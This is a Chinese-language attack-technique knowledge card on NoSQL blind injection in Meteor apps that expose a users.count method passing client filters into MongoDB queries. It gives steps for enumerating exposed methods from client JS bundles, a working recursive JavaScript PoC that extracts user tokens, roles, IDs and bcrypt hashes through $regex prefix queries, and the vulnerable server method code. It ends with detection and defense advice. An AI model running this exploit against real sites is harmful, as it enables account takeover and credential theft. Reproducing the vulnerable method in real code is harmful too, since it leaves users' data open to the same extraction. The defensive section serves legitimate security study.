---
id: web-generic-sqli-meteor-method-exposed-regex-nosql-blind-injection
title: Meteor 公开 method 的 NoSQL 盲注：users.count 把客户端 filter 直接交给 Meteor.users.find(filter).count()，用 $regex 前缀逐字符盲注枚举用户字段
type: scenario
domain: web
path: web/generic/sqli
technique: meteor-method-regex-nosql-blind-injection
tags:
- nosql
- mongodb
- meteor
- regex
- blind-injection
- injection
- nodejs
- method-exposure
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1281
  verified_at: '2026-12-15T01:57:05+08:00'
  notes: 已对照原文与 4 张图片（01.gif 递归 exploit 源码、02 DevTools source map、03 meteor-methods.sh 输出 notes.add/count/remove、04 Shodan 38,105/18,666/9,379 统计）核对：Meteor.methods users.count 透传 filter 到 Meteor.users.find(filter).count()、 前缀盲注、{username,token/role} 示例、方法枚举步骤（bundle var require= 行/美化/grep .call( 与 .methods(）及 Shodan 数据均与原文一致。dedup 复核（dedup_a.out）：recommendation=new，20 候选全 new，top 候选（mongodb-json-concat-regex-blind 0.805 等）为不同入口非同链。
url: /docs/web/generic/sqli/web-generic-sqli-meteor-method-exposed-regex-nosql-blind-injection/
draft: false
kb_aliases:
- Meteor NoSQL 盲注
- Meteor users.count
- Meteor.call filter 注入
- $regex 盲注 枚举 token
- Meteor 方法枚举 meteor-methods.sh
- services.password.bcrypt 枚举
- Meteor 暴露方法
---

## 一句话结论

Meteor 应用把客户端可控的 `filter` 直接传给 `Meteor.users.find(filter).count()` 作为公开 method（如 `users.count`）且不做参数校验时，可在 `Meteor.call` 的参数对象里注入 MongoDB 操作符 `$regex`（`{"username":"<victim>","token":{$regex:"^a.*"}}`），用「返回计数是否为 1」当布尔预言机，按字符集/二分逐字符枚举任意用户字段（token、role、services.password.bcrypt 等）——即「基于正则表达式的 NoSQL 盲注入」；配合从客户端 JS bundle 提取全部公开 method 名（`meteor run --production` 生成 bundle → 最后一 `var require=` 行 → 美化 → grep `.call("` 与 `.methods(`，开发模式可直接看 source map），可批量发现这类暴露方法。

## 原理

- **Meteor method 机制**：客户端 `Meteor.call('method', args, cb)` 调服务器 `Meteor.methods({ 'users.count'({filter}) { return Meteor.users.find(filter).count(); } })`；服务器代码代表客户端执行，**参数来自客户端，方法必须自己做授权/参数校验**。若照原样把客户端对象交给 `find()`，攻击者可传入 MongoDB 查询操作符。
- **$regex 布尔预言机**：MongoDB 查询 `find({username:'kertojasoo', token: {$regex: '^[a-z].*'}}).count()` 命中返回 1、不命中返回 0。先空参数 `{}` 拿总数（原文 1923，说明方法能返回真实计数），再用 `{"username":"kertojasoo"}` 确认返回 1（定位到单个用户）。之后每次把正则收紧：`^[a-m].*`（字符集前半）→ 是否 1 决定字符落在哪半；确认首字符后把已知前缀拼进正则 `^<prefix><candidate>.*` 继续下一字符，逐位恢复完整值（原文称“基于正则表达式的 NoSQL 盲注入”，github gist 有线性搜索脚本，gif 演示即递归 Meteor.call 版本）。
- **为什么要 username 锚定**：count 是按 filter 过滤整个 users 集合的计数；带上 username 把结果缩到某个用户的 1 条记录，`$regex` 匹配该用户字段是否为真（`1`/`0`）才好判断。
- **可枚举的目标字段**：用户文档里的 `token`、`role`，以及 Meteor accounts 的 `services.password.bcrypt`（明文不可得，但可逐字符枚举 bcrypt 哈希——原文提到；拿到后可离线破解）。已登录客户端可在控制台用 `Meteor.user()` 得用户名再枚举。
- **方法枚举**：`meteor build`/`meteor run --production` 会把所有 JS 与模板压成单个 bundle，最后一行 `var require=...` 起是应用代码；美化后 grep `.call("` 与 `.methods(` 得到全部可调用方法名及参数结构；开发模式（Meteor 自动提示 "You're running in development mode"）在 DevTools 的 Sources 里直接能看到 source map（如图 app.js 对应的工程源文件树）→ 直接读 `Meteor.methods` 定义；原文的 meteor-methods.sh 脚本自动下载 bundle、提取应用代码、美化、按方法字典抽方法名（输出如 notes.add/notes.count/notes.remove）。
- **危害现状**：原文引 Shodan：38,105 个 Meteor 主机、17,334 站点使用；其中 9,379 个站点有暴露的 Meteor 方法，平均每应用 ~70 个、总数约 659,746 个公开方法——是攻击面（非必然可利用）。

## 触发条件

- Meteor 应用暴露不使用 `Meteor.methods` 白名单校验的 method，且方法把客户端参数对象直接传进 `Mongo.Collection.find/findOne/count` 等（或查询中直接使用 `$regex`/`$where` 等操作符）。
- 公开方法名可枚举（客户端 bundle 可读）且可被未登录客户端调用（或攻击者有普通账号）。
- 计数等返回值能被客户端拿到（Meteor.call 回调可见）→ 可作为布尔/数值预言机。

## 利用步骤

1. 枚举方法：打开站点 → 查看 JS bundle（`meteor run --production`/源码行 `var require=` 起）→ 美化 → grep `.call("`、`.methods(`；开发模式直接用 DevTools source map；或跑原文的 meteor-methods.sh（www.xxx:3000 的 3000 端口常见）。
2. 找到可疑 method（如 `users.count` 接收 filter）。DevTools 控制台试 `Meteor.call('users.count', {}, console.log)` 拿总数，`{username:'xxx'}` 确认缩小。
3. 构造 `$regex` 盲注：对目标字段用字符集分组测试（`^[a-z]`、`^[a-m]` 二分）→ `res==1` 收敛字符 → 拼前缀递归。
4. 枚举目标字段（`token`、`role`、`services.password.bcrypt`），得到值后视用途利用（登录 token/权限字段；bcrypt 离线破解）。
5. 其它暴露方法同样试参数注入（`$where`、`$ne`、对象字符等），以及越权方法（update/insert/delete）。

## PoC

原文 gif 中的递归线性枚举函数（Meteor 客户端控制台）：

```js
function exploit(user, field, alphabet, data = '', index = 0) {
  Meteor.call('users.count', {username: user, [field]: {$regex: '^' + data + alphabet[index] + '.*'}}, (err, res) => {
    console.log('^' + data + alphabet[index] + '.*', res);
    if (res == 0) { index++; }
    else { data += alphabet[index]; index = 0; }
    if (index >= alphabet.length) { console.log("Done", data); return; }
    setTimeout(() => { exploit(user, field, alphabet, data, index); });
  });
}
exploit('kertojasoo', '_id', 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'.split(''));
```

调用示例：

```js
Meteor.call("users.count", { "username": "kertojasoo", "token": {$regex: '^[a-z].*'} }, console.log);
Meteor.call("users.count", { "username": "kertojasoo", "role": {$regex: '^[a-m].*'} }, console.log);
```

服务端脆弱 method（原文）：

```js
Meteor.methods({
  'users.count'({ filter }) {
    return Meteor.users.find(filter).count();
  }
});
```

## 变体与关联

- 同类 MongoDB 操作符/盲注卡：[[web-generic-sqli-mongodb-expr-function-json-injection-blind]]、[[web-generic-sqli-mongodb-java-json-concat-regex-blind]]、[[web-generic-sqli-mongodb-coupon-json-operator-bypass]]、[[web-generic-sqli-mongodb-where-javascript-injection]]、[[web-nodejs-mongodb-json-operator-injection-prefix-oracle]]。
- 变体：返回值不是 count 而是 find 结果时可用返回条数/字段差异；`$where` 里 JS 布尔盲注；用 `$ne`/`$gt` 做操作符注入绕过登录；不同的字段可直接枚举 `services.password.bcrypt` 哈希再离线破。
- 边界：method 内做了参数 schema 校验（只允许字符串、白名单键）→ $regex 对象会被拒；关闭/未暴露的 method 不可调用；需要登录的方法要普通账号。

## 检测与防御

- 所有 Meteor method 都要授权 + 参数校验：用 `check()`/`Match`/SimpleSchema 严格限定参数类型与字段（拒绝把对象透传进 `find`）；不要让客户端控制查询操作符。
- 客户端 bundle 不可避免暴露方法名——按方法逐个审计，删除调试/统计类 method（count 类尤其注意）。
- 检测：请求/流量中出现 `$regex`、`$where`、`$ne` 等 Mongo 操作符；同一 method 短时间内高频调用且参数为 `^...` 正则前缀（枚举特征）；Shodan 类资产清点里自动识别暴露的 Meteor 方法。
